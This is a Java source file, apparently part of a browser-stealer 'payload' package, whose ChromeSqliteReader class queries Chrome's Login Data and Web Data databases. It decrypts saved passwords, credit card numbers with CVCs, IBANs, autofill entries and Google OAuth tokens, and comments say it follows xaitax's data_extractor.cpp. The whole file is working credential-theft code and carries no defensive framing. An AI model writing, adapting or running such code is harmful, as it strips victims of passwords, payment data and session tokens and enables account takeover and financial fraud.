package dev.jbootstrap.payload.browser;

import java.nio.file.Files;
import java.nio.file.Path;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.ResultSet;
import java.sql.Statement;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

import dev.jbootstrap.payload.api.DevLog;

/**
 * SQLite extractors matching xaitax {@code data_extractor.cpp}:
 * passwords (Login Data + Login Data For Account), form autofill,
 * credit cards + CVC, IBANs, Google token_service.
 */
final class ChromeSqliteReader {

    private static final String LOG = "chrome-sql";

    record AutofillEntry(String name, String value, int count, String profile, String browser) {}

    record PasswordEntry(
            String url, String username, String password, boolean encrypted, String note,
            String profile, String browser) {}

    record CardEntry(
            String name, int month, int year, String number, String cvc, String profile, String browser) {}

    record IbanEntry(String nickname, String iban, String profile, String browser) {}

    record TokenEntry(String service, String token, String bindingKey, String profile, String browser) {}

    private ChromeSqliteReader() {}

    /** Plaintext form autofill (not ABE — name/value table is cleartext). */
    static List<AutofillEntry> readAutofill(Path webData, String profile, String browser) {
        List<AutofillEntry> out = new ArrayList<>();
        if (!isFile(webData)) {
            return out;
        }
        String prof = nz(profile);
        String br = nz(browser);
        try {
            Class.forName("org.sqlite.JDBC");
            try (Connection c = DriverManager.getConnection(jdbc(webData));
                    Statement st = c.createStatement();
                    ResultSet rs = st.executeQuery(
                            "SELECT name, value, count FROM autofill "
                                    + "WHERE value IS NOT NULL AND value != '' ORDER BY count DESC")) {
                while (rs.next()) {
                    out.add(new AutofillEntry(nz(rs.getString(1)), nz(rs.getString(2)), rs.getInt(3), prof, br));
                }
            }
        } catch (Exception e) {
            DevLog.error(LOG, "autofill[" + br + "/" + prof + "]: " + e.getMessage());
        }
        return out;
    }

    /**
     * Passwords — xaitax ExtractPasswords: full GCM plaintext, no 32-byte skip.
     * Reads both {@code Login Data} and {@code Login Data For Account}.
     */
    static List<PasswordEntry> readPasswords(
            Path loginData, Path loginDataForAccount, Path localState, byte[] abeKey32,
            String profile, String browser) {
        List<PasswordEntry> out = new ArrayList<>();
        out.addAll(readPasswordsDb(loginData, localState, abeKey32, profile, browser, "logins"));
        out.addAll(readPasswordsDb(loginDataForAccount, localState, abeKey32, profile, browser, "account"));
        return out;
    }

    private static List<PasswordEntry> readPasswordsDb(
            Path loginData, Path localState, byte[] abeKey32, String profile, String browser, String source) {
        List<PasswordEntry> out = new ArrayList<>();
        if (!isFile(loginData)) {
            return out;
        }
        String prof = nz(profile);
        String br = nz(browser);
        try {
            Class.forName("org.sqlite.JDBC");
            // Same query as xaitax — no username filter
            try (Connection c = DriverManager.getConnection(jdbc(loginData));
                    Statement st = c.createStatement();
                    ResultSet rs = st.executeQuery(
                            "SELECT origin_url, username_value, password_value FROM logins")) {
                while (rs.next()) {
                    String origin = nz(rs.getString(1));
                    String user = nz(rs.getString(2));
                    byte[] blob = rs.getBytes(3);
                    if (blob == null || blob.length == 0) {
                        continue;
                    }
                    String pwd = ChromeOsCrypt.decryptSecret(blob, localState, abeKey32);
                    boolean enc = pwd == null;
                    String note = "";
                    if (enc) {
                        if (blob.length >= 3 && blob[0] == 'v' && blob[1] == '2' && blob[2] == '0') {
                            note = "v20 decrypt failed (" + source + ")";
                        } else if (blob.length >= 3 && blob[0] == 'v' && blob[1] == '1' && blob[2] == '0') {
                            note = "v10 decrypt failed (" + source + ")";
                        } else {
                            note = "unknown blob (" + source + ")";
                        }
                    } else if ("account".equals(source)) {
                        note = "Login Data For Account";
                    }
                    out.add(new PasswordEntry(origin, user, pwd == null ? "" : pwd, enc, note, prof, br));
                }
            }
        } catch (Exception e) {
            DevLog.error(LOG, "passwords[" + br + "/" + prof + "/" + source + "]: " + e.getMessage());
        }
        return out;
    }

    /** Credit cards + CVC — xaitax ExtractCards. */
    static List<CardEntry> readCards(Path webData, Path localState, byte[] abeKey32, String profile, String browser) {
        List<CardEntry> out = new ArrayList<>();
        if (!isFile(webData)) {
            return out;
        }
        String prof = nz(profile);
        String br = nz(browser);
        try {
            Class.forName("org.sqlite.JDBC");
            try (Connection c = DriverManager.getConnection(jdbc(webData))) {
                Map<String, String> cvcMap = new HashMap<>();
                try (Statement st = c.createStatement();
                        ResultSet rs = st.executeQuery(
                                "SELECT guid, value_encrypted FROM local_stored_cvc")) {
                    while (rs.next()) {
                        String guid = rs.getString(1);
                        byte[] blob = rs.getBytes(2);
                        if (guid == null || blob == null || blob.length == 0) {
                            continue;
                        }
                        String cvc = ChromeOsCrypt.decryptSecret(blob, localState, abeKey32);
                        if (cvc != null) {
                            cvcMap.put(guid, cvc);
                        }
                    }
                } catch (Exception e) {
                    DevLog.warn(LOG, "cvc[" + prof + "]: " + e.getMessage());
                }

                try (Statement st = c.createStatement();
                        ResultSet rs = st.executeQuery(
                                "SELECT guid, name_on_card, expiration_month, expiration_year, "
                                        + "card_number_encrypted FROM credit_cards")) {
                    while (rs.next()) {
                        String guid = rs.getString(1);
                        byte[] blob = rs.getBytes(5);
                        if (blob == null || blob.length == 0) {
                            continue;
                        }
                        String number = ChromeOsCrypt.decryptSecret(blob, localState, abeKey32);
                        if (number == null) {
                            continue;
                        }
                        String cvc = guid != null && cvcMap.containsKey(guid) ? cvcMap.get(guid) : "";
                        out.add(new CardEntry(
                                nz(rs.getString(2)),
                                rs.getInt(3),
                                rs.getInt(4),
                                number,
                                cvc,
                                prof,
                                br));
                    }
                }
            }
        } catch (Exception e) {
            DevLog.error(LOG, "cards[" + br + "/" + prof + "]: " + e.getMessage());
        }
        return out;
    }

    /** IBANs — xaitax ExtractIBANs. */
    static List<IbanEntry> readIbans(Path webData, Path localState, byte[] abeKey32, String profile, String browser) {
        List<IbanEntry> out = new ArrayList<>();
        if (!isFile(webData)) {
            return out;
        }
        String prof = nz(profile);
        String br = nz(browser);
        try {
            Class.forName("org.sqlite.JDBC");
            try (Connection c = DriverManager.getConnection(jdbc(webData));
                    Statement st = c.createStatement();
                    ResultSet rs = st.executeQuery(
                            "SELECT value_encrypted, nickname FROM local_ibans")) {
                while (rs.next()) {
                    byte[] blob = rs.getBytes(1);
                    if (blob == null || blob.length == 0) {
                        continue;
                    }
                    String iban = ChromeOsCrypt.decryptSecret(blob, localState, abeKey32);
                    if (iban == null) {
                        continue;
                    }
                    out.add(new IbanEntry(nz(rs.getString(2)), iban, prof, br));
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "iban[" + br + "/" + prof + "]: " + e.getMessage());
        }
        return out;
    }

    /** Google OAuth tokens — xaitax ExtractTokens. */
    static List<TokenEntry> readTokens(Path webData, Path localState, byte[] abeKey32, String profile, String browser) {
        List<TokenEntry> out = new ArrayList<>();
        if (!isFile(webData)) {
            return out;
        }
        String prof = nz(profile);
        String br = nz(browser);
        try {
            Class.forName("org.sqlite.JDBC");
            try (Connection c = DriverManager.getConnection(jdbc(webData))) {
                boolean hasBinding = true;
                String sql = "SELECT service, encrypted_token, binding_key FROM token_service";
                Statement st = null;
                ResultSet rs = null;
                try {
                    st = c.createStatement();
                    rs = st.executeQuery(sql);
                } catch (Exception e) {
                    if (st != null) {
                        try {
                            st.close();
                        } catch (Exception ignored) {
                            /* ignore */
                        }
                    }
                    hasBinding = false;
                    sql = "SELECT service, encrypted_token FROM token_service";
                    st = c.createStatement();
                    rs = st.executeQuery(sql);
                }
                try (Statement stAuto = st; ResultSet rsAuto = rs) {
                    while (rsAuto.next()) {
                        byte[] blob = rsAuto.getBytes(2);
                        if (blob == null || blob.length == 0) {
                            continue;
                        }
                        String token = ChromeOsCrypt.decryptSecret(blob, localState, abeKey32);
                        if (token == null) {
                            continue;
                        }
                        String binding = "";
                        if (hasBinding) {
                            byte[] bKey = rsAuto.getBytes(3);
                            if (bKey != null && bKey.length > 0) {
                                String dec = ChromeOsCrypt.decryptSecret(bKey, localState, abeKey32);
                                if (dec != null) {
                                    binding = dec;
                                }
                            }
                        }
                        out.add(new TokenEntry(nz(rsAuto.getString(1)), token, binding, prof, br));
                    }
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "tokens[" + br + "/" + prof + "]: " + e.getMessage());
        }
        return out;
    }

    private static boolean isFile(Path p) {
        return p != null && Files.isRegularFile(p);
    }

    private static String jdbc(Path db) {
        return "jdbc:sqlite:" + db.toAbsolutePath();
    }

    private static String nz(String s) {
        return s == null ? "" : s;
    }
}
